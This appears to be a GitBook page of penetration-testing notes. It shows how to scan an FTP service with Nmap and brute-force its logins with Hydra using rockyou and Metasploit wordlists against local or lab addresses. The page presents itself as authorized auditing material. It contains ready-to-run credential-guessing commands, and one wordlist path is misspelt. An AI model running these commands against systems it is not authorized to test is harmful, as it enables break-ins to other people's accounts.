---
description: >-
  FTP brute force testing notes for Hydra, Nmap service enumeration, credential
  validation, anonymous access checks, and authorized password auditing.
icon: folder-open
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# FTP - Brute Force Attack

1. Run the following command with [Nmap](/broken/pages/VKgEPiVZh1ABqX1E62on) to check the FTP version and look for known vulnerabilities:

```bash
nmap -sCV -p21 127.0.0.1
```

2. The installed version is **7.93** and no known vulnerabilities are detected.

<figure><img src="../../.gitbook/assets/Pasted image 20230808192334.png" alt=""><figcaption></figcaption></figure>

3. Run a brute force attack with **Hydra**. Lowercase `-l` or `-p` means the username or password is fixed; uppercase `-L` or `-P` means Hydra reads values from a file.

```bash
hydra -l jordan -P /usr/share/wordlists/rockyou.txt ftp://127.0.0.1 -t 15
```

4. Valid credentials are found.

<div data-full-width="false"><figure><img src="../../.gitbook/assets/Pasted image 20230808193422.png" alt=""><figcaption></figcaption></figure></div>

**FTP brute force with common user and password wordlists**

{% code overflow="wrap" %}
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-frameword/data/wordlists/unix_passwords.txt 10.10.10.10. -t 4 ftp
```
{% endcode %}
